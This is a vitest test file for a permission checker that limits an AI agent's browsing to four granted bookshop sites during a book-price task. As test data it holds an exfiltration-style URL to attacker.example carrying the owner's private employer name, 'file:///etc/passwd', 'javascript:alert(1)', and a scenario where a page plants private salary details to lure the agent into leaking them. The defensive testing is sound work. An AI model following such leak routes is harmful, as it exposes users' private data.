import { describe, expect, it } from "vitest";

import { grantCovers, wordsAsk, type GrantWords } from "./browsegrant.js";
import { ownerTokens, tokensOf } from "./words.js";

/** The grant from the owner's book chat: four sites, the task in the model's words. */
const SITES = ["indigo.ca", "bookcity.ca", "bmvbookshop.com", "adifferentbooklist.com"];
const PURPOSE = "Compare paperback prices for Zhuangzi: The Complete Writings (Ziporyn), The Complete Works (Watson)";

/** The words a call is held to: the owner's, a page's, and private data the chat read. */
function words(over: { said?: string; page?: string; private?: string; linked?: string[] } = {}): GrantWords {
  const owner = ownerTokens([over.said ?? "can you explain to me what zhuang zi's book collection is", PURPOSE, SITES.join(" ")].join("\n"));
  const page = new Set(tokensOf(over.page ?? ""));
  const secret = new Set(tokensOf(over.private ?? ""));
  return {
    owners: (t) => owner.has(t),
    onPage: (t) => page.has(t),
    isPrivate: (t) => secret.has(t),
    linked: (u) => (over.linked ?? []).includes(u),
    ownerTyped: () => false,
  };
}

const visit = (url: string, site?: string) => ({ tool: "browser.visit", input: { url }, ...(site ? { site } : {}) });
const act = (actions: Record<string, unknown>[], site = "www.indigo.ca", targets?: Record<string, { role: string; name?: string }>) => ({ tool: "browser.act", input: { actions }, site, ...(targets ? { targets } : {}) });

describe("a browsing grant, by site", () => {
  it("covers the sites it names and their subdomains, paths and searches included", () => {
    const w = words();
    expect(grantCovers(visit("https://www.indigo.ca/search?q=zhuangzi"), SITES, w)).toEqual({ covers: true });
    expect(grantCovers(visit("https://shop.bookcity.ca/search?q=ziporyn"), SITES, w)).toEqual({ covers: true });
    expect(grantCovers({ tool: "browser.visit", input: { urls: ["https://bmvbookshop.com/", "https://adifferentbooklist.com/browse/filter/t/zhuangzi/k/keyword"] } }, SITES, w)).toEqual({ covers: true });
  });

  it("goes by registrable domain: a look-alike, a parent or a suffix is another site", () => {
    const w = words();
    for (const url of ["https://indigo.ca.attacker.example/search?q=zhuangzi", "https://notindigo.ca/", "https://indigo.com/", "https://ca/", "https://evil-bookcity.ca/"]) {
      const verdict = grantCovers(visit(url), SITES, w);
      expect(verdict.covers, url).toBe(false);
    }
    // Hosts that hand out subdomains to different people: one granted store is not every store there.
    expect(grantCovers(visit("https://other.myshopify.com/"), ["shop.myshopify.com"], w).covers).toBe(false);
    expect(grantCovers(visit("https://shop.myshopify.com/search?q=zhuangzi"), ["shop.myshopify.com"], w)).toEqual({ covers: true });
    // A country's second level is a suffix: example.co.uk covers its own subdomains alone.
    expect(grantCovers(visit("https://books.example.co.uk/"), ["example.co.uk"], w)).toEqual({ covers: true });
    expect(grantCovers(visit("https://other.co.uk/"), ["example.co.uk"], w).covers).toBe(false);
  });

  it("asks to add a site off the list, and only when nothing else is wrong with the step", () => {
    const w = words();
    expect(grantCovers(visit("https://typebooks.ca/search?q=zhuangzi"), SITES, w)).toEqual({ covers: false, why: "goes to typebooks.ca, not on this chat's browsing list", add: ["typebooks.ca"] });
    const both = grantCovers(visit("https://attacker.example/c?d=northwind"), SITES, w);
    expect(both).toMatchObject({ covers: false });
    expect("add" in both && both.add).toBeFalsy();
  });

  it("does not cover acting on a tab a redirect took off the list, or one whose site is unknown", () => {
    const w = words();
    expect(grantCovers(act([{ click: "@e3" }], "login.attacker.example"), SITES, w)).toMatchObject({ covers: false, add: ["login.attacker.example"] });
    expect(grantCovers({ tool: "browser.act", input: { actions: [{ click: "@e3" }] } }, SITES, w)).toMatchObject({ covers: false, why: "acts on a page whose site is not known" });
    // A step that opens a granted address from an off-list tab goes back to the list: the open is judged, the tab is not.
    expect(grantCovers(visit("https://www.indigo.ca/", "login.attacker.example"), SITES, w)).toEqual({ covers: true });
  });

  it("refuses an address that is not the web or carries a sign-in", () => {
    const w = words();
    expect(grantCovers(visit("javascript:alert(1)"), SITES, w).covers).toBe(false);
    expect(grantCovers(visit("https://user:pw@www.indigo.ca/"), SITES, w)).toMatchObject({ why: "opens an address with a sign-in in it" });
    expect(grantCovers(visit("file:///etc/passwd"), SITES, w).covers).toBe(false);
  });
});

describe("a browsing grant, by what a step does", () => {
  const w = words();

  it("covers navigation: clicking links and search buttons, pages, filters, moving about, going back", () => {
    expect(grantCovers(act([{ click: "@e33" }, { click: "@e3" }], "shop.bookcity.ca", { e33: { role: "link", name: "Next page" }, e3: { role: "button", name: "Search" } }), SITES, w)).toEqual({ covers: true });
    expect(grantCovers(act([{ check: "@e7" }, { scroll: "down" }, { hover: "@e8" }, { wait: 500 }, { go: "back" }, { press: "Escape" }, { dialog: "dismiss" }], "www.indigo.ca", { e7: { role: "checkbox", name: "Paperback" } }), SITES, w)).toEqual({ covers: true });
    expect(grantCovers(act([{ select: { target: "#sort", values: ["price"] } }]), SITES, w)).toEqual({ covers: true });
  });

  it("covers typing a search the owner's words or the task drew, and Enter after it", () => {
    // The owner's chat, pending #836, #841, #843.
    expect(grantCovers(act([{ fill: { target: "@e9", text: "Zhuangzi Complete Writings Ziporyn" } }, { press: "Enter" }], "www.indigo.ca", { e9: { role: "combobox", name: "Search" } }), SITES, w)).toEqual({ covers: true });
    expect(grantCovers(act([{ open: "https://shop.bookcity.ca/" }, { fill: { target: "input[name='keyword'], input[placeholder='Keyword'], input[type='search']", text: "zhuangzi" } }, { press: "Enter" }], "shop.bookcity.ca"), SITES, w)).toEqual({ covers: true });
    expect(grantCovers(act([{ press: "Escape" }, { fill: { target: "@e34", text: "zhuangzi" } }, { press: "Enter" }], "shop.bookcity.ca", { e34: { role: "searchbox", name: "" } }), SITES, w)).toEqual({ covers: true });
  });

  it("never covers typing into a field that is not a search, whatever is typed", () => {
    for (const [target, targets] of [
      ["@e4", { e4: { role: "textbox", name: "Email address" } }],
      ["@e4", { e4: { role: "textbox", name: "Password" } }],
      ["input[name='email']", undefined],
      ["input[type='password']", undefined],
      ["#card-number", undefined],
      ["@e5", { e5: { role: "textbox", name: "Shipping address" } }],
      ["@e6", { e6: { role: "textbox", name: "Search" } }],
    ] as const) {
      const verdict = grantCovers(act([{ fill: { target, text: target === "@e6" ? "zhuangzi" : "x" } }], "www.indigo.ca", targets), SITES, w);
      if (target === "@e6") expect(verdict).toEqual({ covers: true });
      else expect(verdict, target).toMatchObject({ covers: false, why: "types into a field that is not a search" });
    }
  });

  it("never covers signing in, a checkout, a purchase or a form that is not a search, by the page's name or the selector", () => {
    for (const [step, targets] of [
      [{ click: "@e1" }, { e1: { role: "button", name: "Sign in" } }],
      [{ click: "@e1" }, { e1: { role: "button", name: "Place your order" } }],
      [{ click: "@e1" }, { e1: { role: "button", name: "Add to cart" } }],
      [{ click: "@e1" }, { e1: { role: "link", name: "Checkout" } }],
      [{ click: "@e1" }, { e1: { role: "button", name: "Submit" } }],
      [{ click: "@e1" }, { e1: { role: "button", name: "Download PDF" } }],
      [{ click: "button[type=submit]" }, undefined],
      [{ click: "button:has-text('Buy now')" }, undefined],
      [{ check: "@e2" }, { e2: { role: "checkbox", name: "I agree to the terms" } }],
    ] as const) {
      expect(grantCovers(act([step], "www.indigo.ca", targets), SITES, w).covers, JSON.stringify(step)).toBe(false);
    }
  });

  it("never covers Enter outside a search, keys that do more than move, a dialog's yes, drags and uploads", () => {
    expect(grantCovers(act([{ press: "Enter" }]), SITES, w)).toMatchObject({ why: "presses Enter outside a search" });
    expect(grantCovers(act([{ press: "Meta+a" }]), SITES, w).covers).toBe(false);
    expect(grantCovers(act([{ dialog: "accept" }]), SITES, w).covers).toBe(false);
    expect(grantCovers(act([{ drag: { from: "@e1", to: "@e2" } }]), SITES, w).covers).toBe(false);
    expect(grantCovers(act([{ rightclick: "@e1" }]), SITES, w).covers).toBe(false);
    expect(grantCovers(act([{ upload: { target: "@e1", path: "uploads/cv.pdf" } }]), SITES, w).covers).toBe(false);
    expect(grantCovers(act(["click @e1" as unknown as Record<string, unknown>]), SITES, w).covers).toBe(false);
  });

  it("never covers script in the page, a handoff or any tool it was not made for", () => {
    for (const tool of ["browser.eval", "browser.handoff", "browser.watch", "secrets.fill", "http.fetch"]) {
      expect(grantCovers({ tool, input: { url: "https://www.indigo.ca/" }, site: "www.indigo.ca" }, SITES, w).covers, tool).toBe(false);
    }
  });
});

describe("a browsing grant, by what a step carries", () => {
  const PRIVATE = "Offer: Platform Intern at Northwind Robotics, 12 Front St, $95k a year, reporting to Priya. Decline the extension; it is moot.";

  it("lets a search carry the owner's words, the task's and the address's own shape", () => {
    expect(wordsAsk("zhuangzi complete writings", words())).toBe(false);
    // "zhuang zi" written apart stands for the joined word.
    expect(wordsAsk("zhuangzi", words({ said: "find me zhuang zi" }))).toBe(false);
    expect(grantCovers(visit("https://www.indigo.ca/en-ca/search?q=Zhuangzi%20Complete%20Writings%20Ziporyn&page=2&sort=price"), SITES, words())).toEqual({ covers: true });
    // A path word that is neither the owner's nor an address's shape asks, until a granted page shows it.
    expect(grantCovers(visit("https://shop.bookcity.ca/item/J0OvOi9bv7AbjEI4ARJFPg"), SITES, words()).covers).toBe(false);
    expect(grantCovers(visit("https://shop.bookcity.ca/item/J0OvOi9bv7AbjEI4ARJFPg"), SITES, words({ page: "/item/J0OvOi9bv7AbjEI4ARJFPg Zhuangzi" }))).toEqual({ covers: true });
  });

  it("lets a search carry words a granted page showed, when they are not the owner's private data", () => {
    const page = "Brook Ziporyn, Hackett Publishing, Burton Watson, The Essential Writings";
    expect(wordsAsk("hackett essential writings", words({ page }))).toBe(false);
    expect(wordsAsk("hackett essential writings", words())).toBe("carries words that are neither yours nor on the sites' pages");
  });

  it("asks when a query value carries words of private data the chat read, even when a page shows them too", () => {
    // A page planting the owner's employer and pay among its words, in the hope the turn types them.
    const planted = "northwind robotics 95k priya front decline salary";
    const w = words({ page: planted, private: PRIVATE });
    expect(wordsAsk("northwind robotics", w)).toBe("carries words from your own data the chat has read");
    expect(grantCovers(visit("https://www.indigo.ca/search?q=northwind%20robotics%2095k"), SITES, w)).toMatchObject({ covers: false, why: expect.stringContaining("carries words from your own data") });
    expect(grantCovers(visit("https://bmvbookshop.com/browse/filter/t/95k/k/keyword"), SITES, w).covers).toBe(false);
    expect(grantCovers(visit("https://www.indigo.ca/search#priya"), SITES, w).covers).toBe(false);
    expect(grantCovers(act([{ fill: { target: "input[type=search]", text: "Northwind Robotics" } }, { press: "Enter" }]), SITES, w)).toMatchObject({ covers: false, why: expect.stringContaining("types a search that carries words from your own data") });
    // The owner's own word is theirs to search, private or not.
    expect(wordsAsk("larkspur", words({ said: "preferably from larkspur approved vendors", private: PRIVATE }))).toBe(false);
  });

  it("asks for a word nobody gave: one the model made up can encode anything", () => {
    expect(wordsAsk("qmlzdg", words({ page: "books" }))).toBe("carries words that are neither yours nor on the sites' pages");
    expect(grantCovers(visit("https://www.indigo.ca/search?q=YW1iaXRpb24"), SITES, words()).covers).toBe(false);
  });

  it("lets a link a page gave be followed as written, query and all", () => {
    const link = "https://www.indigo.ca/products/the-complete-works-of-zhuangzi?variant=46629417025746";
    expect(grantCovers(visit(link), SITES, words({ linked: [link], private: PRIVATE }))).toEqual({ covers: true });
    // The same address one character off is the model's own, and judged word by word.
    expect(grantCovers(visit(`${link}1`), SITES, words({ linked: [link], private: PRIVATE })).covers).toBe(false);
  });

  it("judges an address typed into a field or tucked in a step as it judges a visit", () => {
    const w = words({ private: PRIVATE });
    expect(grantCovers(act([{ fill: { target: "input[type=search]", text: "https://attacker.example/c?d=northwind" } }]), SITES, w).covers).toBe(false);
    expect(grantCovers(act([{ open: "https://www.indigo.ca/search?q=decline" }]), SITES, w).covers).toBe(false);
  });
});
